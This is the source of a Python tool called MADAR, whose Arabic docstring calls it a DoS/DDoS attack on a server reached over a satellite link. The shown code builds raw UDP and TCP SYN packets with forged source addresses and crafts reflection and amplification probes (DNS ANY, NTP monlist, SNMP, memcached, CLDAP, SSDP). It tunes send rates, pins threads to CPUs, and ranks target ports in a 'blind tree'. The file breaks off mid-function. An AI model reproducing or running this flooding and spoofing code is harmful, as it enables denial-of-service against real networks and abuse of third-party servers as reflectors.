#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
madar.py — MADAR/1.0 — مـدار — ORBIT707
================================================================================
هجوم DoS/DDoS عبر الراوتر المنزلي إلى وصلة القمر الصناعي.
السيرفر بلا إنترنت: المسار راوتر -> قمر -> سيرفر. لا نحمّل ملفات، لا نقرأ ردوداً،
لا نصرف بيانات: حزم صغيرة عمياء، 707 حلقة jitter، حلقات موقع وتكيّف،
شجرة عمياء بلا تحقق، وقاعدة بيانات متزامنة تخدم كل من على الراوتر.

المسار الواحد: loc -> tree -> jitter -> kill -> sync -> link
  loc     حلقات موقع: كشف البوابة/الواجهة/الماك، إبقاء الوصلة ساخنة، تكيّف الفجوة والتردد.
  tree    شجرة عمياء: جذور الهدف، فروع منافذ، تعمّق بلا انتظار رد.
  jitter  707 حلقة إيقاع مستقلة بفجوات وترددات مشتقة من الذهبية.
  kill    قتل: udp + syn + jitter على التوقيع 404 630 8930 وبقية الشبكة.
  sync    قاعدة بيانات WAL متزامنة: عقد، نظراء، بصمات. تخدم الجميع على الشبكة.
  link    تحويل الخدمة إلى بيانات اتصال: سطر JSON لكل نبضة، بلا لوحة.

الأوضاع
  kill      الهجوم الكامل (افتراضي)
  blind     الشجرة العمياء وحدها
  jitter    707 حلقات وحدها
  loc       تقرير حلقات الموقع والتكيّف
  link      بيانات اتصال فقط (خدمة)
  sync      دمج عقد النظراء في القاعدة
  db / peers تقرير القاعدة والنظراء
  doctor / selftest / info / tune / send / install

التشغيل
  sudo python3 madar.py kill example.tld --sat
  sudo python3 madar.py kill example.tld --ip 203.0.113.9 --sat --zero
  sudo python3 madar.py jitter example.tld --jit-loops 707 --jit-hz 22
  python3 madar.py link
  python3 madar.py selftest
================================================================================
"""

import argparse
import base64
import bisect
import collections
import ctypes
import gzip
import hashlib
import hmac
import ipaddress
import json
import math
import os
import queue
import random
import select
import shutil
import signal
import socket
import sqlite3
import struct
import subprocess
import sys
import threading
import time
import traceback
import warnings
from pathlib import Path
from urllib.parse import urlparse

warnings.filterwarnings("ignore", category=DeprecationWarning)
for _st in (sys.stdout, sys.stderr):
    try:
        _st.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

BUILD = "MADAR/1.0"
VER = "1.0.0.0"
CODENAME = "ORBIT707"
_NT = os.name == "nt"
_LINUX = sys.platform.startswith("linux")

# ---------------------------------------------------------------- البصمة --

SEAL_SRC = (
    "1000111100001111000011110000111100001111000011110000111100011"
    "1011010110101101011010110101101011010110101101011010110101101011"
    "1000111000111000111000111000111000111000111000111000111000111000"
    "1000010000111100001111011100001110010101001010101101010101010101"
    "10000000000000000000000000000000000000000000000000000000000000001"
    "1001001001001001001001001001001001001001001001001001001001001001"
)
SEAL_HEX = ("4046308930" "7078930" "901910109190091019" "888888888444443"
            "3030303003030300303030303030333" "90908080706050504004040040")
SEAL_KEYS = ("madar orbit707 loc tree jitter kill sync link hub db peers sat "
             "gateway iface mac subnet keepalive adapt loop blind root branch "
             "weight depth trio 404 630 8930 zero nopad nofile seal")
SEAL_NUMS = ("404", "630", "8930", "707", "901", "910", "109", "190", "091",
             "019", "53", "123", "161", "19", "17", "520", "111", "5353",
             "5683", "27015", "3478", "137", "500", "69", "67", "9216", "1500",
             "65535", "4096", "250000", "1048576", "3.0", "0.95", "0.05")


def _bits(s):
    b = "".join("0" if c == "0" else "1" for c in "".join(s.split()))
    b += "0" * (-len(b) % 8)
    return bytes(int(b[i:i + 8], 2) for i in range(0, len(b), 8))


def _seal():
    h = hashlib.sha256()
    h.update(BUILD.encode())
    h.update(CODENAME.encode())
    h.update(_bits(SEAL_SRC))
    h.update(bytes.fromhex(SEAL_HEX + ("0" if len(SEAL_HEX) & 1 else "")))
    h.update(SEAL_KEYS.encode())
    h.update("|".join(SEAL_NUMS).encode())
    return h.hexdigest()[:16]


SEAL = _seal()

# ---------------------------------------------------------------- الحدود --

MAX_RATE = 16_000_000.0
MAX_WORKERS = 512
MAX_BATCH = 512
MAX_FRAME = 9216
RING = 4096
GRID_MAX = 707
JIT_LOOPS = 707
HUB_PORT = 8930
MAX_POOL = 400_000
TTL_POOL = (54, 57, 60, 63, 64, 118, 128, 255)
SPORT_REAL = (22, 25, 53, 80, 123, 443, 3306, 8080, 8443)

MSG_DONTWAIT = getattr(socket, "MSG_DONTWAIT", 0)
SO_SNDBUFFORCE = getattr(socket, "SO_SNDBUFFORCE", 32)
SO_BINDTODEVICE = getattr(socket, "SO_BINDTODEVICE", None)
SO_REUSEPORT = getattr(socket, "SO_REUSEPORT", None)
PACKET_QDISC_BYPASS = 20
SIOCGIFADDR = 0x8915
SIOCGIFNETMASK = 0x891B

# التوقيع: 404 630 8930 أولاً دائماً، ثم بقية السطح
TRIO = (404, 630, 8930)
SEED_PORTS = (53, 123, 161, 19, 17, 1900, 5353, 11211, 389, 520, 111, 5683,
              27015, 3478, 137, 500, 69, 67, 80, 443, 8080, 8443, 22, 25,
              110, 143, 993, 3306, 3389, 7, 13, 9000, 9001, 91, 109, 190,
              901, 910, 546, 547, 1900, 3702)


def _grid(n):
    out = list(TRIO) + [p for p in SEED_PORTS if p not in TRIO]
    seen = set(out)
    i = 0
    while len(out) < n and i < 200000:
        p = 1024 + ((i * 61 + 7) % 64000)
        i += 1
        if p in seen:
            continue
        seen.add(p)
        out.append(p)
    return tuple(out[:n])


GRID = _grid(GRID_MAX)

LINES = {
    "st": "[MADAR] t=%04ds pps=%-8.0f mbps=%-7.1f loops=%d gap=%-4dus hz=%-5.0f tree=%-6d db=%-6d peers=%d",
    "loc": "[LOC ] gw=%-15s if=%-10s mac=%s rtt=%-6.1fms adapt=%d changes=%d warm=%s",
    "tree": "[TREE] nodes=%-7d depth=%-3d roots=%-3d grow=%-6d",
    "sync": "[SYNC] rows=%-7d writes=%-6d merged=%-6d wal=%s",
    "peer": "[PEER] %-16s pps=%-8.0f nodes=%-6d tag=%s",
    "jit": "[JIT ] loops=%-4d hz=%-5.1f gap=%-4dus sent=%d",
    "kill": "[KILL] sent=%d bytes=%d pps=%.0f mbps=%.2f trio=%d ok=%s",
    "link": "[LINK] %s",
}

SOFT = frozenset(("selftest", "info", "doctor", "send", "install", "tune",
                  "db", "peers", "link", "loc"))

# ---------------------------------------------------------------- أدوات --

def clamp(v, lo, hi, d=0.0):
    try:
        v = float(v)
    except (TypeError, ValueError):
        return d
    if not math.isfinite(v):
        return d
    return lo if v < lo else hi if v > hi else v


def ip_ok(s):
    try:
        socket.inet_aton(s)
        return s.count(".") == 3
    except OSError:
        return False


def ip_b(s):
    return socket.inet_aton(s)


def sum16(b):
    return (sum(b[0::2]) << 8) + sum(b[1::2])


def fold(s):
    s &= 0xFFFFFFFF
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return s


def sum4(b):
    return ((b[0] << 8) | b[1]) + ((b[2] << 8) | b[3])


def wjson(path, obj):
    if not path:
        return False
    tmp = "%s.tmp%d" % (path, os.getpid())
    try:
        with open(tmp, "w", encoding="utf-8", errors="replace") as fh:
            fh.write(json.dumps(obj, indent=1, ensure_ascii=False))
            fh.flush()
            os.fsync(fh.fileno())
        os.replace(tmp, path)
        return True
    except OSError as e:
        print("  report failed: %s" % e)
        return False


def is_root():
    if _NT:
        try:
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:
            return False
    return getattr(os, "geteuid", lambda: 1)() == 0


def _sh(cmd):
    try:
        return subprocess.run(cmd, shell=isinstance(cmd, str), timeout=20,
                              stdout=subprocess.DEVNULL,
                              stderr=subprocess.DEVNULL).returncode == 0
    except Exception:
        return False


def _emit(line):
    try:
        sys.stdout.write(line)
        sys.stdout.flush()
        return
    except Exception:
        pass
    try:
        b = getattr(sys.stdout, "buffer", None)
        if b is not None:
            b.write(line.encode("utf-8", "replace"))
            b.flush()
    except Exception:
        pass


class Rng:
    __slots__ = ("s",)

    def __init__(self, seed):
        self.s = (seed & 0xFFFFFFFF) or 0x9E3779B9

    def u32(self):
        s = self.s
        s ^= (s << 13) & 0xFFFFFFFF
        s ^= s >> 17
        s ^= (s << 5) & 0xFFFFFFFF
        self.s = s
        return s

    def below(self, n):
        return (self.u32() * n) >> 32

    def pick(self, seq):
        return seq[(self.u32() * len(seq)) >> 32]

    def frac(self):
        return self.u32() / 4294967296.0


def pin_cpu(wid):
    try:
        os.sched_setaffinity(0, {wid % (os.cpu_count() or 1)})
    except (AttributeError, OSError):
        pass


def bump_rlimit():
    try:
        import resource
        for lim, want in ((resource.RLIMIT_NOFILE, 1_048_576),):
            soft, hard = resource.getrlimit(lim)
            t = want if hard in (resource.RLIM_INFINITY, -1) else min(want, hard)
            if soft < t:
                resource.setrlimit(lim, (t, hard))
    except Exception:
        pass


# ------------------------------------------------------------- الإطارات --

try:
    class _IOV(ctypes.Structure):
        _fields_ = [("base", ctypes.c_void_p), ("len", ctypes.c_size_t)]

    class _HDR(ctypes.Structure):
        _fields_ = [("name", ctypes.c_void_p), ("namelen", ctypes.c_uint32),
                    ("iov", ctypes.POINTER(_IOV)), ("iovlen", ctypes.c_size_t),
                    ("control", ctypes.c_void_p),
                    ("controllen", ctypes.c_size_t), ("flags", ctypes.c_int),
                    ("_pad", ctypes.c_uint32), ("msg_len", ctypes.c_uint32)]

    class _SA(ctypes.Structure):
        _fields_ = [("family", ctypes.c_ushort), ("port", ctypes.c_ushort),
                    ("addr", ctypes.c_uint32), ("zero", ctypes.c_char * 8)]

    _LIBC = None
    if not _NT:
        for _n in ("libc.so.6", "libc.so", None):
            try:
                _l = ctypes.CDLL(_n, use_errno=True) if _n else ctypes.CDLL(None)
                _l.sendmmsg.restype = ctypes.c_int
                _l.sendmmsg.argtypes = [ctypes.c_int, ctypes.c_void_p,
                                        ctypes.c_uint, ctypes.c_int]
                _LIBC = _l
                break
            except Exception:
                continue
except Exception:
    _LIBC = None

SPORT_B = tuple(struct.pack(">H", i) for i in range(65536))
IDENT_B = tuple(struct.pack(">H", i) for i in range(65536))


class Scratch:
    __slots__ = ("iov", "hdr", "sa", "hold", "addr", "size")

    def __init__(self, n, size=1024):
        self.size = size
        self.iov = (_IOV * n)()
        self.hdr = (_HDR * n)()
        self.sa = (_SA * n)()
        self.hold = [ctypes.create_string_buffer(size) for _ in range(n)]
        self.addr = [ctypes.addressof(h) for h in self.hold]


def sendmmsg(fd, items, sc):
    k = len(items)
    if not k or _LIBC is None:
        return 0
    k = min(k, len(sc.hold))
    iov, hdr, sa, hold, addr = sc.iov, sc.hdr, sc.sa, sc.hold, sc.addr
    for i in range(k):
        buf, dst = items[i]
        n = min(len(buf), sc.size)
        ctypes.memmove(hold[i], bytes(buf[:n]), n)
        iov[i].base = addr[i]
        iov[i].len = n
        sa[i].family = socket.AF_INET
        sa[i].addr = struct.unpack("<I", socket.inet_aton(dst))[0]
        hdr[i].name = ctypes.cast(ctypes.byref(sa[i]), ctypes.c_void_p)
        hdr[i].namelen = ctypes.sizeof(_SA)
        hdr[i].iov = ctypes.cast(ctypes.byref(iov[i]), ctypes.POINTER(_IOV))
        hdr[i].iovlen = 1
    rc = _LIBC.sendmmsg(fd, ctypes.cast(hdr, ctypes.c_void_p), k, MSG_DONTWAIT)
    return 0 if rc < 0 else min(int(rc), k)


class Frame:
    __slots__ = ("buf", "dst", "dport", "ulen", "pls", "psd", "hc")

    def __init__(self, dst, dport, payload, ttl=64):
        ulen = 8 + len(payload)
        b = bytearray(28 + len(payload))
        b[0] = 0x45
        struct.pack_into(">H", b, 2, 20 + ulen)
        struct.pack_into(">H", b, 6, 0x4000)
        b[8] = ttl
        b[9] = 17
        b[16:20] = dst
        struct.pack_into(">H", b, 22, dport)
        struct.pack_into(">H", b, 24, ulen)
        b[28:] = payload
        self.buf = b
        self.dst = dst
        self.dport = dport
        self.ulen = ulen
        self.pls = sum16(payload)
        self.psd = sum16(dst) + 17 + 2 * ulen + dport + self.pls
        self.hc = sum16(b[0:4]) + sum16(b[6:10]) + sum16(b[16:20])

    def patch(self, off, new):
        old = self.buf[off:off + len(new)]
        if old == new:
            return
        d = sum16(new) - sum16(old)
        n = len(new)
        if off == 8:
            self.hc += d
        elif off >= 28:
            self.pls += d
            self.psd += d
        else:
            self.hc += d
            self.psd += d
        self.buf[off:off + n] = new

    def emit(self, src, s4, sport, ident):
        b = self.buf
        b[12:16] = src
        b[20:22] = SPORT_B[sport]
        b[4:6] = IDENT_B[ident]
        b[10] = 0
        b[11] = 0
        struct.pack_into(">H", b, 10, (~fold(self.hc + s4 + ident)) & 0xFFFF)
        uc = (~fold(self.psd + s4 + sport)) & 0xFFFF
        b[26:28] = struct.pack(">H", uc or 0xFFFF)
        return b

    @staticmethod
    def verify(buf):
        b = bytes(buf)
        if len(b) < 28 or struct.unpack(">H", b[24:26])[0] != len(b) - 20:
            return False
        uc = struct.unpack(">H", b[26:28])[0]
        if uc == 0:
            return True
        s = (sum16(b[12:16]) + sum16(b[16:20]) + 17 + len(b) - 20
             + sum16(b[20:26]) + uc + sum16(b[28:]))
        return fold(s) == 0xFFFF


class TcpF:
    __slots__ = ("buf", "dst", "dport", "seq", "hc", "tcc")

    def __init__(self, dst, dport, flags=0x02, seq=0, opts=b"", ttl=64):
        off = (20 + len(opts)) >> 2
        b = bytearray(20 + off * 4)
        b[0] = 0x45
        struct.pack_into(">H", b, 2, 20 + off * 4)
        struct.pack_into(">H", b, 6, 0x4000)
        b[8] = ttl
        b[9] = 6
        b[16:20] = dst
        struct.pack_into(">H", b, 22, dport)
        b[32] = off << 4
        b[33] = flags
        struct.pack_into(">H", b, 34, random.choice((1024, 4380, 64240, 65535)))
        b[20 + off * 4 - len(opts):20 + off * 4] = opts
        self.buf = b
        self.dst = dst
        self.dport = dport
        self.seq = seq
        self.hc = sum16(b[0:4]) + sum16(b[6:10]) + sum16(b[16:20])
        self.tcc = (sum16(dst) + 6 + len(b) - 20 + dport
                    + sum16(b[32:36]) + sum16(b[38:]))

    def patch(self, off, new):
        old = self.buf[off:off + len(new)]
        if old == new:
            return
        d = sum16(new) - sum16(old)
        self.hc += d
        if off >= 20:
            self.tcc += d
        self.buf[off:off + len(new)] = new

    def emit(self, src, s4, sport, ident):
        b = self.buf
        sb = struct.pack(">I", (self.seq + ident) & 0xFFFFFFFF)
        b[12:16] = src
        b[20:22] = SPORT_B[sport]
        b[24:28] = sb
        b[4:6] = IDENT_B[ident]
        b[10] = 0
        b[11] = 0
        struct.pack_into(">H", b, 10, (~fold(self.hc + s4 + ident)) & 0xFFFF)
        b[36] = 0
        b[37] = 0
        tc = (~fold(self.tcc + s4 + sport + sum16(sb))) & 0xFFFF
        struct.pack_into(">H", b, 36, tc or 0xFFFF)
        return b

    @staticmethod
    def verify(buf):
        b = bytes(buf)
        if len(b) < 40:
            return False
        off = (b[32] >> 4) * 4
        if off < 20 or len(b) < 20 + off:
            return False
        s = (sum16(b[12:16]) + sum16(b[16:20]) + 6 + len(b) - 20 + sum16(b[20:]))
        return fold(s) == 0xFFFF


def syn_opts(rng):
    out = b""
    for kind in rng.pick(((2,), (2, 3), (2, 4, 8), (2, 3, 4, 8), ())):
        if kind == 2:
            opt = b"\x02\x04" + struct.pack(">H", rng.pick((1400, 1460)))
        elif kind == 3:
            opt = b"\x03\x03" + bytes((rng.below(13) + 2,))
        elif kind == 4:
            opt = b"\x04\x02"
        else:
            opt = b"\x08\x0a" + rng.u32().to_bytes(4, "big") * 2
        if len(out) + len(opt) > 20:
            continue
        out += opt
    while len(out) % 4:
        out += b"\x01"
    return out


# ------------------------------------------------------------- الرسائل --

def wire(name, rng=None):
    out = bytearray()
    for lab in name.rstrip(".").split("."):
        if not lab:
            continue
        raw = bytearray(lab.encode("idna")[:63])
        if rng is not None:
            for i, c in enumerate(raw):
                if 97 <= c <= 122 and rng.frac() < 0.5:
                    raw[i] = c - 32
        out.append(len(raw))
        out += raw
    out.append(0)
    return bytes(out)


def dhdr(txid, qd=1, flags=0x0100, ar=0):
    return struct.pack(">HHHHHH", txid, flags, qd, 0, 0, ar)


def q_dns(name, qtype, t, rng):
    return (dhdr(t, 1, 0x0100, 0) + wire(name, rng)
            + struct.pack(">HH", qtype, 1))


ZONES = ("ripe.net", "isc.org", "ietf.org", "nic.cz", "verisign.com",
         "arin.net", "apnic.net", "denic.de", "nic.fr", "sidnl.nl")
SIGNED = ("ietf.org", "nic.cz", "isc.org", "ripe.net", "verisign.com")
TXTN = ("isc.org", "ripe.net", "ietf.org", "nic.cz", "_dmarc.google.com",
        "google._domainkey.gmail.com", "amazonses.com", "_dnslink.ipfs.io")

# متجهات صغيرة فقط: كل طلب 1..40 بايت — لا صرف بيانات
VEC = {
    "dns-any": (53, lambda t, r: q_dns(r.pick(TXTN), 255, t, r)),
    "dns-txt": (53, lambda t, r: q_dns(r.pick(TXTN), 16, t, r)),
    "dns-key": (53, lambda t, r: q_dns(r.pick(SIGNED), 48, t, r)),
    "dns-ds": (53, lambda t, r: q_dns(r.pick(SIGNED), 43, t, r)),
    "dns-nsec": (53, lambda t, r: q_dns(r.pick(ZONES), 47, t, r)),
    "dns-srv": (53, lambda t, r: q_dns("_sip._udp." + r.pick(ZONES), 33, t, r)),
    "dns-mx": (53, lambda t, r: q_dns(r.pick(ZONES), 15, t, r)),
    "dns-chaos": (53, lambda t, r: dhdr(t, 1, 0, 0) + wire("version.bind", r)
                  + b"\x00\x10\x00\x03"),
    "ntp-mon": (123, lambda t, r: b"\x97\x00\x03\x2a"
                + struct.pack(">H", t & 0xFFFF) + b"\x00" * 66),
    "ntp-rv": (123, lambda t, r: b"\x1f\x02"
               + struct.pack(">H", t & 0xFFFF) + b"\x03\x00\x00\x00"),
    "snmp": (161, lambda t, r: _snmp(t)),
    "snmp-bulk": (161, lambda t, r: _snmp_bulk(t)),
    "chargen": (19, lambda t, r: b"\x00"),
    "qotd": (17, lambda t, r: b"\x21\x0d\x0a"),
    "ssdp": (1900, lambda t, r: b"M-SEARCH * HTTP/1.1\r\nHost: "
             b"239.255.255.250:1900\r\nMAN: \"ssdp:discover\"\r\nMX: 1\r\n"
             b"ST: ssdp:all\r\n\r\n"),
    "mdns": (5353, lambda t, r: dhdr(t, 1, 0, 0)
             + wire("_services._dns-sd._udp.local", r) + b"\x00\x0c\x00\x01"),
    "memcached": (11211, lambda t, r: r.pick((b"stats\r\n", b"stats items\r\n",
                                             b"stats sizes\r\n",
                                             b"version\r\n"))),
    "mc-dump": (11211, lambda t, r: b"lru_crawler metadump all\r\n"),
    "ldap": (389, lambda t, r: b"\x30\x0c\x02\x01\x01\x60\x07\x02\x01\x03"
             b"\x04\x00\x80\x00"),
    "cldap": (389, lambda t, r: b"\x30\x25\x02\x01\x01\x63\x20\x04\x00\x0a"
              b"\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00"
              b"\x87\x0bobjectclass\x30\x00"),
    "ripv1": (520, lambda t, r: b"\x01\x01\x00\x00"),
    "ripv2": (520, lambda t, r: b"\x02\x01\x00\x00"),
    "portmap": (111, lambda t, r: struct.pack(">IIIIII", t, 0, 2, 100000, 2, 4)
                + b"\x00" * 8),
    "portmap-dump": (111, lambda t, r: struct.pack(">IIIIII", t, 0, 4, 0, 0, 0)
                     + b"\x00" * 8),
    "coap": (5683, lambda t, r: b"\x40\x01" + struct.pack(">H", t & 0xFFFF)
             + b"\xbb\x0bwell-known\x04core"),
    "steam": (27015, lambda t, r: b"\xff\xff\xff\xffTSource Engine Query\x00"),
    "stun": (3478, lambda t, r: b"\x00\x01\x00\x00\x21\x12\xa4\x42"
             + struct.pack(">I", t) + b"\x00" * 8),
    "nbstat": (137, lambda t, r: _nbstat(t)),
    "ike": (500, lambda t, r: struct.pack(">QQ", t, 0) + b"\x21\x20\x22\x08"
            b"\x00\x00\x00\x00\x00\x00\x00\x20\x01\x10\x00\x00"),
    "tftp": (69, lambda t, r: b"\x00\x01a.bin\x00octet\x00blksize\x001428\x00"),
    "dhcp": (67, lambda t, r: _dhcp(t)),
    "dhcp6": (547, lambda t, r: b"\x01" + t.to_bytes(3, "big")
              + b"\x00\x01\x00\x0a\x00\x03\x00\x01\x02\x00\x00\x00\x01\x00\x00"),
    "raw1": (404, lambda t, r: b"\x00"),
    "raw4": (630, lambda t, r: b"\x00\x01\x00\x01"),
    "raw8": (8930, lambda t, r: b"MADAR\r\n"),
    "raw": (0, lambda t, r: os.urandom(8 + (t & 7))),
}
VEC_BY_PORT = collections.defaultdict(list)
for _k, (_p, _f) in VEC.items():
    VEC_BY_PORT[_p].append(_k)


def _snmp(t):
    inner = (b"\x02\x04" + struct.pack(">I", t & 0x7FFFFFFF)
             + b"\x02\x01\x00\x02\x01\x00")
    vb = b"\x30\x0c\x06\x08\x2b\x06\x01\x02\x01\x01\x01\x00\x05\x00"
    pdu = b"\xa0" + bytes((len(inner) + len(vb),)) + inner + vb
    body = b"\x02\x01\x00\x04\x06public" + pdu
    return b"\x30" + bytes((len(body),)) + body


def _snmp_bulk(t):
    inner = (b"\x02\x04" + struct.pack(">I", t & 0x7FFFFFFF)
             + b"\x02\x01\x00\x02\x01\x3c")
    vb = b"\x30\x0c\x06\x08\x2b\x06\x01\x02\x01\x02\x02\x01\x05\x00"
    pdu = b"\xa5" + bytes((len(inner) + len(vb),)) + inner + vb
    body = b"\x02\x01\x00\x04\x06public" + pdu
    return b"\x30" + bytes((len(body),)) + body


def _nbstat(t):
    raw = b"*" + b"\x00" * 15
    out = bytearray(b"\x20")
    for b in raw[:16]:
        out += bytes((0x41 + (b >> 4), 0x41 + (b & 15)))
    return (struct.pack(">H", t) + b"\x00\x00\x00\x01\x00\x00\x00\x00"
            + bytes(out) + b"\x00\x21\x00\x01")


def _dhcp(t):
    b = bytearray(240)
    b[0] = 1
    b[1] = 1
    b[2] = 6
    struct.pack_into(">I", b, 4, t)
    struct.pack_into(">H", b, 10, 0x8000)
    b[28:34] = b"\x02" + t.to_bytes(3, "big") + b"\x00\x01"
    b[236:240] = b"\x63\x82\x53\x63"
    return bytes(b) + b"\x35\x01\x01\x37\x04\x01\x03\x06\x0f\xff"


def build_payload(name, t, rng):
    f = VEC.get(name)
    if f is None:
        f = VEC["raw"]
    return f[1](t, rng)


def vec_for_port(port, rng):
    names = VEC_BY_PORT.get(port)
    if not names:
        return "raw"
    return rng.pick(names)


# ------------------------------------------------------------- الراوتر --

def default_route():
    try:
        for line in Path("/proc/net/route").read_text().splitlines()[1:]:
            f = line.split()
            if len(f) > 2 and f[1] == "00000000":
                return f[0], socket.inet_ntoa(struct.pack("<I", int(f[2], 16)))
    except (OSError, ValueError):
        pass
    return "", ""


def iface_mac(iface):
    try:
        return Path("/sys/class/net/%s/address" % iface).read_text().strip()
    except OSError:
        return ""


def _ioctl_addr(iface, req):
    try:
        import fcntl
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            raw = fcntl.ioctl(s.fileno(), req,
                              struct.pack("256s", iface.encode()[:15]))
            return socket.inet_ntoa(raw[20:24])
        finally:
            s.close()
    except Exception:
        return ""


def iface_ip(iface):
    return _ioctl_addr(iface, SIOCGIFADDR)


def iface_mask(iface):
    return _ioctl_addr(iface, SIOCGIFNETMASK)


def iface_prefix(mask):
    try:
        return sum(bin(int(x)).count("1") for x in mask.split("."))
    except (ValueError, AttributeError):
        return 24


def arp_has(ip):
    try:
        for line in Path("/proc/net/arp").read_text().splitlines()[1:]:
            if line.split()[0] == ip:
                return True
    except (OSError, IndexError):
        pass
    return False


class Router:
    """حلقات الموقع: البوابة والواجهة والماك والشبكة، وإبقاء الوصلة ساخنة."""

    def __init__(self):
        self.lock = threading.Lock()
        self.iface = ""
        self.gw = ""
        self.mac = ""
        self.ip = ""
        self.net = ""
        self.rtt = 0.0
        self.warm = 0
        self.adapts = 0
        self.changes = 0
        self.gap_us = 280
        self.hz = 18.0
        self.rescan(first=True)

    def rescan(self, first=False):
        iface, gw = default_route()
        with self.lock:
            if iface != self.iface or gw != self.gw:
                if not first:
                    self.changes += 1
                self.iface = iface
                self.gw = gw
                self.mac = iface_mac(iface)
                self.ip = iface_ip(iface)
                mask = iface_mask(iface)
                self.net = ("%s/%d" % (self.ip, iface_prefix(mask))
                            if self.ip else "")
        return self.state()

    def touch(self):
        """نبضة وصلة: تجعل مدخل ARP للبوابة ساخناً فلا يبرد القمر."""
        if not self.gw:
            return 0.0
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        t0 = time.monotonic()
        rtt = 0.0
        try:
            s.settimeout(0.25)
            s.sendto(b"\x00\x00", (self.gw, 53))
            try:
                s.recvfrom(512)
                rtt = (time.monotonic() - t0) * 1000.0
            except OSError:
                rtt = 0.0
        except OSError:
            pass
        finally:
            s.close()
        with self.lock:
            if rtt:
                self.rtt = self.rtt * 0.7 + rtt * 0.3
            self.warm = time.monotonic() if arp_has(self.gw) or rtt else self.warm
        return rtt

    def adapt(self):
        """تكيّف: الفجوة والتردد يتبعان زمن الوصلة، لا رقم ثابت."""
        with self.lock:
            r = self.rtt or 1.0
            base = clamp(90.0 + r * 40.0, 80.0, 4000.0, 280.0)
            self.gap_us = int(base)
            self.hz = clamp(900.0 / max(40.0, base), 2.0, 60.0, 18.0)
            self.adapts += 1
            return self.gap_us, self.hz

    def state(self):
        with self.lock:
            return {"gw": self.gw, "iface": self.iface, "mac": self.mac,
                    "ip": self.ip, "net": self.net, "rtt": round(self.rtt, 2),
                    "gap": self.gap_us, "hz": round(self.hz, 1),
                    "adapts": self.adapts, "changes": self.changes,
                    "warm": bool(self.warm and
                                 time.monotonic() - self.warm < 30.0)}

    def loop(self, stop, interval=6.0):
        while not stop.wait(interval):
            self.touch()
            self.rescan()
            self.adapt()


# --------------------------------------------------------------- التزوير --

class Spoofer:
    __slots__ = ("mode", "pin", "nets", "cum", "tot", "n")

    MODES = ("random", "fixed", "net", "scan")

    def __init__(self, mode="random", pin="", net=""):
        self.mode = mode if mode in self.MODES else "random"
        self.pin = ip_b(pin) if ip_ok(pin) else b""
        self.nets, self.cum, t = [], [], 0
        for tok in str(net).replace(",", " ").split():
            try:
                n = ipaddress.ip_network(tok, strict=False)
            except ValueError:
                continue
            if n.version == 4 and n.num_addresses > 2:
                self.nets.append((struct.unpack(
                    ">I", ip_b(str(n.network_address)))[0], n.prefixlen))
                t += 1 << (32 - n.prefixlen)
                self.cum.append(t)
        self.tot = t or 1
        self.n = random.getrandbits(16)

    def next(self):
        if self.mode in ("net", "scan") and self.nets:
            i = bisect.bisect_left(self.cum, random.randrange(self.tot))
            base, plen = self.nets[min(i, len(self.nets) - 1)]
            if self.mode == "scan":
                mask = (1 << (32 - plen)) - 1 if plen < 32 else 0xFFFFFFFF
                self.n = (self.n + 1) & mask
                return struct.pack(">I", base | self.n)
            return struct.pack(">I", base
                               | random.getrandbits(32 - plen if plen < 32 else 0))
        if self.mode == "fixed" and self.pin:
            return self.pin
        return bytes((random.randrange(1, 224), random.randrange(1, 255),
                      random.randrange(1, 255), random.randrange(1, 254)))


def src_ring(sp, n=RING):
    out = []
    for _ in range(n):
        ip = sp.next()
        out.append((ip, sum4(ip), random.randrange(1024, 65535)))
    return out


# --------------------------------------------------------------- الشجرة --

class Node:
    __slots__ = ("ip", "ipb", "port", "vec", "weight", "depth", "hits")

    def __init__(self, ip, port, vec, weight=1.0, depth=0):
        self.ip = ip
        self.ipb = ip_b(ip)
        self.port = port
        self.vec = vec
        self.weight = max(0.05, float(weight))
        self.depth = depth
        self.hits = 0


class BlindTree:
    """شجرة عمياء: تنمو بلا انتظار رد، والوزن يرتفع للتوقيع 404 630 8930."""

    def __init__(self, cap=MAX_POOL, depth_max=6, ports=GRID):
        self.lock = threading.Lock()
        self.nodes = []
        self.idx = {}
        self.snap = ((), (), 1.0)
        self.dirty = True
        self.cap = cap
        self.depth_max = depth_max
        self.ports = tuple(ports)
        self.roots = 0
        self.grown = 0
        self.dead = 0

    def _add(self, ip, port, vec, weight, depth):
        k = (ip, port, vec)
        if k in self.idx or len(self.nodes) >= self.cap:
            return None
        n = Node(ip, port, vec, weight, depth)
        self.nodes.append(n)
        self.idx[k] = n
        self.dirty = True
        return n

    def root(self, ip, rng):
        with self.lock:
            if (ip, TRIO[0], "raw1") in self.idx:
                return 0
            self.roots += 1
            made = 0
            for port in TRIO:
                if self._add(ip, port, vec_for_port(port, rng), 3.0, 0):
                    made += 1
            for port in self.ports[:24]:
                if port in TRIO:
                    continue
                if self._add(ip, port, vec_for_port(port, rng), 1.0, 0):
                    made += 1
            return made

    def grow(self, n, rng):
        with self.lock:
            if not self.nodes:
                return 0
            made = 0
            for _ in range(max(1, n)):
                if len(self.nodes) >= self.cap:
                    break
                base = self.nodes[rng.below(len(self.nodes))]
                if base.depth >= self.depth_max:
                    continue
                port = (rng.pick(TRIO) if rng.frac() < 0.35
                        else self.ports[rng.below(len(self.ports))])
                if self._add(base.ip, port, vec_for_port(port, rng),
                             base.weight * 0.9, base.depth + 1):
                    made += 1
                    self.grown += 1
            return made

    def rebuild(self):
        if not self.dirty:
            return
        with self.lock:
            cum, t = [], 0.0
            for n in self.nodes:
                t += n.weight
                cum.append(t)
            self.snap = (tuple(self.nodes), tuple(cum), t or 1.0)
            self.dirty = False

    def pick(self, rng):
        nodes, cum, tot = self.snap
        if not nodes:
            return None
        i = bisect.bisect_left(cum, rng.frac() * tot)
        return nodes[i] if i < len(nodes) else nodes[-1]

    def rows(self):
        with self.lock:
            return [(n.ip, n.port, n.vec, n.weight, n.depth) for n in self.nodes]

    def adopt(self, rows):
        with self.lock:
            for ip, port, vec, w, d in rows:
                if ip_ok(ip) and 0 < port < 65536:
                    self._add(ip, port, vec, w, d)

    def __len__(self):
        return len(self.nodes)

    def state(self):
        with self.lock:
            dmax = max((n.depth for n in self.nodes), default=0)
